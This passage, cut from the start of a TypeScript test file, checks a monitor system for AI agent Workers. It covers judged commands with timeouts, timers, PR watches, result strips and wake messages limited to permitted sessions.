	await nextTurn();
	expect(w.ran.map((command) => command.argv.join(" "))).toEqual(["gh pr list"]);
});

test("a command whose judge never answers fails within its own timeoutMs, saying it was not judged", async () => {
	const w = world();
	await addCommand(w, "open-prs", COMMAND_SOURCE);
	await w.store.patchCheck("monitor-1", (current) => ({ ...current, source: 'await api.run(["gh", "pr", "view", "42"], { timeoutMs: 100 }); return { status: "ok", summary: "read" };', updatedAt: "2026-10-09T13:00:00.000Z" }));
	const { asked } = w.holdJudgments();
	const ticking = w.monitorRunner.tick(w.tend, running);
	await asked;
	await w.clock.advance(100);
	await ticking;
	expect(await w.only()).toMatchObject({ last: { status: "error", summary: "gh pr view 42 was not judged within 100 ms." } });
	expect(w.ran.map((command) => command.argv.join(" "))).toEqual(["gh pr list"]);
});

test("a command judged slowly runs with only what is left of its timeoutMs", async () => {
	const w = world();
	await addCommand(w, "open-prs", COMMAND_SOURCE);
	await w.store.patchCheck("monitor-1", (current) => ({ ...current, source: 'await api.run(["gh", "pr", "view", "42"], { timeoutMs: 1000 }); return { status: "ok", summary: "read" };', updatedAt: "2026-10-09T13:00:00.000Z" }));
	const { asked, answer } = w.holdJudgments();
	const ticking = w.monitorRunner.tick(w.tend, running);
	await asked;
	await w.clock.advance(400);
	answer({ verdict: "allowed", reason: "Allowed late.", standing: true });
	await ticking;
	expect(w.ran.at(-1)).toMatchObject({ argv: ["gh", "pr", "view", "42"], timeoutMs: 600 });
});

test("a station stop aborts a running check's fetch and leaves the monitor as it stood", async () => {
	const w = world();
	await w.add(actOnce);
	const before = await w.only();
	const fetching = w.hang();
	const stopping = new AbortController();
	const ticking = w.runner().tick(w.tend, stopping.signal);
	await fetching;

	stopping.abort();
	await ticking;

	expect(await w.only()).toEqual(before);
	expect(w.mail).toEqual([]);
	expect(w.calls).toEqual([]);
});

test("an archived Worker's monitor no longer runs and is removed from the store", async () => {
	const w = world();
	await w.add({ when: "change", once: false, then: { kind: "mail" } });
	w.archive();
	expect(await w.runner().tick(w.tend, running)).toEqual({});
	expect(await w.store.list()).toEqual([]);
	expect(w.mail).toEqual([]);
});

test("a Worker wakes itself at a time through addMonitor's timer kind, kept by its slot until it is archived", async () => {
	const w = world();
	const due = new Date(w.clock.now() + 60 * 60_000).toISOString();
	await w.actions.addAny(w.tend, { kind: "timer", name: "standup", at: due, description: "post the standup" }, { kind: "agent", sessionId: OWNER }, running);
	expect(await w.store.list()).toMatchObject([{ kind: "timer", slot: "s1", sessionId: OWNER, timer: { at: due, dueAt: due } }]);
	await expect(w.actions.addAny(w.tend, { name: "half", source: SOURCE }, { kind: "agent", sessionId: OWNER }, running)).rejects.toThrow("A check monitor needs");
	await w.runner().tick(w.tend, running);
	await w.sessionMonitors.pass({ send: async () => undefined, invoke: async () => undefined }, []);
	expect(await w.store.list()).toHaveLength(1);
	w.archive();
	await w.runner().tick(w.tend, running);
	expect(await w.store.list()).toEqual([]);
});

test("the Lead Worker holds its own monitors, apart from any Worker's, and a Worker cannot touch them", async () => {
	const w = world();
	const lead = { kind: "lead" as const, sessionId: "sess-lead" };
	const { monitorId } = await w.actions.wakeAt({ name: "nine-am", everyMinutes: 24 * 60 }, lead);
	await w.add({ when: "change", once: false, then: { kind: "mail" } });
	expect((await w.actions.list({}, lead)).monitors.map((monitor) => monitor.name)).toEqual(["nine-am"]);
	expect((await w.actions.list({}, { kind: "agent", sessionId: OWNER })).monitors.map((monitor) => monitor.name)).toEqual(["upstream-done"]);
	await expect(w.actions.remove({ monitorId }, { kind: "agent", sessionId: OWNER })).rejects.toThrow("another Worker");
	await w.runner().tick(w.tend, running);
	expect((await w.actions.list({}, lead)).monitors).toHaveLength(1);
	await w.actions.remove({ monitorId }, lead);
	expect((await w.actions.list({}, lead)).monitors).toEqual([]);
});

const STRIP: MonitorResult[] = [
	{ at: "2026-10-09T12:00:00.000Z", status: "ok" },
	{ at: "2026-10-09T12:00:30.000Z", status: "alert" },
	{ at: "2026-10-09T12:01:00.000Z", status: "error" },
	{ at: "2026-10-09T12:01:30.000Z", status: "ok" },
];

test("a check keeps its last results as a strip, when it last alerted, and its next run; its fact carries them with its when and then", async () => {
	const w = world();
	await w.add({ when: "turns-alert", once: false, then: { kind: "mail" } });
	const runner = w.runner();
	w.alert();
	await w.clock.advance(30_000);
	await runner.tick(w.tend, running);
	w.fail(new Error("Source unavailable"));
	await w.clock.advance(30_000);
	await runner.tick(w.tend, running);
	w.ok();
	await w.clock.advance(30_000);
	const facts = await runner.tick(w.tend, running);
	expect(await w.only()).toMatchObject({ recent: STRIP, alertedAt: "2026-10-09T12:00:30.000Z" });
	expect(facts[OWNER]).toEqual([{
		id: "monitor-1",
		name: "upstream-done",
		enabled: true,
		status: "ok",
		summary: "upstream ok",
		at: "2026-10-09T12:01:30.000Z",
		runs: 4,
		ran: null,
		failures: 0,
		alertedAt: "2026-10-09T12:00:30.000Z",
		firedAt: "2026-10-09T12:00:30.000Z",
		next: "2026-10-09T12:02:00.000Z",
		when: "when it turns alert",
		then: "mail",
		recent: STRIP,
	}]);
});

test("the strip keeps only the last eight results, and a paused check has no next run", async () => {
	const w = world();
	await w.add({ when: "every-alert", once: true, then: update });
	const runner = w.runner();
	for (let run = 0; run < 9; run += 1) {
		await w.clock.advance(30_000);
		await runner.tick(w.tend, running);
	}
	expect((await w.only()).recent?.map((result) => result.at)).toEqual(
		[2, 3, 4, 5, 6, 7, 8, 9].map((step) => new Date(Date.parse("2026-10-09T12:00:00.000Z") + step * 30_000).toISOString()),
	);
	w.fail(new Error("Source unavailable"));
	for (let run = 0; run < 3; run += 1) await runner.tick(w.tend, running);
	const [fact] = (await runner.tick(w.tend, running))[OWNER] ?? [];
	expect(fact).toMatchObject({ status: "paused", failures: 3, next: null, when: "on every alert, once", then: "run backlog.update" });
});

test("a timer's fact fires at its time, every N minutes, or both, mails its owner, and runs next at its due time", async () => {
	const w = world();
	const due = new Date(w.clock.now() + 60 * 60_000).toISOString();
	const everyDue = new Date(w.clock.now() + 30 * 60_000).toISOString();
	const owner = { sessionId: OWNER, slot: "s1" };
	await w.sessionMonitors.wakeAt(owner, { name: "standup", at: due });
	await w.sessionMonitors.wakeAt(owner, { name: "pulse", everyMinutes: 30 });
	await w.sessionMonitors.wakeAt(owner, { name: "daily", at: due, everyMinutes: 24 * 60 });
	const facts = (await w.runner().tick(w.tend, running))[OWNER] ?? [];
	const waiting = { enabled: true, status: "pending" as const, then: "mail", at: null, runs: 0, ran: null, failures: 0, alertedAt: null, firedAt: null, recent: [] };
	expect(facts).toEqual([
		{ ...waiting, id: "monitor-1", name: "standup", when: `at ${due}`, next: due, summary: `next at ${due}` },
		{ ...waiting, id: "monitor-2", name: "pulse", when: "every 30 min", next: everyDue, summary: `next at ${everyDue}` },
		{ ...waiting, id: "monitor-3", name: "daily", when: `at ${due}, every 1440 min`, next: due, summary: `next at ${due}` },
	]);
});

test("a timer more than 10 minutes past its due time reads late since then; 2 minutes past it still reads its next time", async () => {
	const w = world();
	const owner = { sessionId: OWNER, slot: "s1" };
	const stuck = new Date(w.clock.now() + 5 * 60_000).toISOString();
	const fresh = new Date(w.clock.now() + 18 * 60_000).toISOString();
	await w.sessionMonitors.wakeAt(owner, { name: "stuck", at: stuck });
	await w.sessionMonitors.wakeAt(owner, { name: "fresh", at: fresh });
	await w.clock.advance(20 * 60_000);
	const facts = (await w.runner().tick(w.tend, running))[OWNER] ?? [];
	expect(facts.map((fact) => [fact.name, fact.summary])).toEqual([["stuck", `late since ${stuck}`], ["fresh", `next at ${fresh}`]]);
});

test("a timer saved with neither a time nor a period is refused, so no fact fires on an empty when", async () => {
	const w = world();
	await expect(w.sessionMonitors.wakeAt({ sessionId: OWNER, slot: "s1" }, { name: "never" })).rejects.toThrow("Give at, everyMinutes or both");
	expect(await w.runner().tick(w.tend, running)).toEqual({});
});

test("a PR watch's fact names its PRs and what they must reach in words, says what it does then, and has no next run", async () => {
	const w = world();
	const owner = { sessionId: OWNER, slot: "s1" };
	const allowed = async () => ({ ok: true as const });
	const unread = { lastRead: async () => [], live: async () => new Map<number, string>() };
	await w.sessionMonitors.watchPrs(owner, { name: "green", prs: ["12", "#14"], require: ["ci-green-at-head", "bot-approved-at-head"] }, allowed, unread);
	await w.sessionMonitors.watchPrs(owner, { name: "open-green", prs: ["open"], require: ["ci-green-at-head"] }, allowed, unread);
	const facts = (await w.runner().tick(w.tend, running))[OWNER] ?? [];
	expect(facts).toMatchObject([
		{ name: "green", status: "pending", when: "#12, #14 reach CI green at head and bot approval at head", then: "mail", next: null, recent: [], summary: "waits on CI green at head and bot approval at head" },
		{ name: "open-green", status: "pending", when: "open PRs reach CI green at head", then: "mail", next: null, recent: [] },
	]);
});

const PREVIEW_SOURCE = 'const read = await api.run(["gh", "pr", "view", "3580", "--json", "comments"], { timeoutMs: 40000 }); return { status: read.stdout.includes("Preview live") ? "alert" : "ok", summary: read.stdout };';

test("a check whose gh read goes through PRs fits its budget when PRs answers as the request arrives", async () => {
	const kit = requestTestKit({ stations: ["workers", "fixers"] });
	const turn = () => new Promise<void>((resolve) => setImmediate(resolve));
	const stop = new AbortController();
	const answered: string[][] = [];
	const prs = gitHubAnswererOf("fixers", { workers: "workers", repository: "brian/tend", repositories: ["brian/tend"] }, { wait: turn, warn: () => {} });
	const answering = prs.watch(kit.handle("fixers"), { run: async (argv) => {
		answered.push([...argv]);
		return { exitCode: 0, stdout: "🚀 Preview live", stderr: "" };
	} }, stop.signal);
	let started = 0;
	const w = world({ commandsOf: (clock) => {
		started = clock.now();
		return routedGitHubRunner(kit.handle("workers"), "fixers", { run: async () => { throw new Error("gh ran locally"); } }, { now: () => clock.now(), wait: async (ms) => { await turn(); await clock.advance(ms); }, newId: () => "preview" });
	} });
	const added = await w.actions.add(w.tend, { name: "preview-live", source: PREVIEW_SOURCE, timeoutSeconds: 60, when: "turns-alert", once: true, then: { kind: "mail" } }, { kind: "agent", sessionId: OWNER }, running);
	stop.abort();
	await answering;
	expect(added.first).toMatchObject({ status: "alert", summary: "🚀 Preview live" });
	expect(answered).toEqual([["gh", "pr", "view", "3580", "--repo", "brian/tend", "--json", "comments"]]);
	expect(w.clock.now() - started).toBeLessThan(60_000);
});

const SUB_WORKER = "sess-sunny-jaguar";
const wakeSub = { kind: "wake", to: SUB_WORKER, body: "The preview is live: run the smoke test." };

test("a wake monitor delivers its body to the named sub-Worker when it fires, and mails its owner nothing", async () => {
	const w = world();
	w.rostered(SUB_WORKER, { role: "background", supervisor: OWNER });
	expect(await w.add({ when: "turns-alert", once: true, then: wakeSub })).toMatchObject({ first: { status: "ok" } });
	const runner = w.runner();
	w.alert();
	await runner.tick(w.tend, running);
	await runner.tick(w.tend, running);
	expect(w.mail).toHaveLength(1);
	expect(w.mail[0]).toStartWith(`${SUB_WORKER}: `);
	expect(w.mail[0]).toContain("The preview is live: run the smoke test.");
	expect(await w.only()).toMatchObject({ enabled: false, then: wakeSub });
	expect(await runner.tick(w.tend, running)).toMatchObject({ [OWNER]: [{ then: `wake ${SUB_WORKER}` }] });
});

test("a wake monitor is refused at add for a session its owner may not mail, and then.act with sessions.send points to then.wake", async () => {
	const w = world();
	w.rostered("sess-stranger", { role: "background", supervisor: "sess-someone-else" });
	await expect(w.add({ when: "turns-alert", once: true, then: { ...wakeSub, to: "sess-stranger" } })).rejects.toThrow("sess-stranger");
	await expect(w.add({ when: "turns-alert", once: true, then: { ...wakeSub, to: "sess-unknown" } })).rejects.toThrow("sess-unknown");
	await expect(w.add({ when: "turns-alert", once: true, then: { kind: "act", action: "sessions.send", input: '{"id":"sess-sunny-jaguar","body":"go"}' } })).rejects.toThrow('{ kind: "wake", to, body }');
	expect(await w.store.list()).toEqual([]);
});

test("a wake monitor may wake a Worker under the same supervisor as its owner", async () => {
	const w = world();
	w.rostered("sess-lead", { role: "frontline" });
	w.rostered(SUB_WORKER, { role: "background", supervisor: "sess-lead" });
	w.supervise("sess-lead");
	expect(await w.add({ when: "turns-alert", once: true, then: wakeSub })).toMatchObject({ first: { status: "ok" } });
});
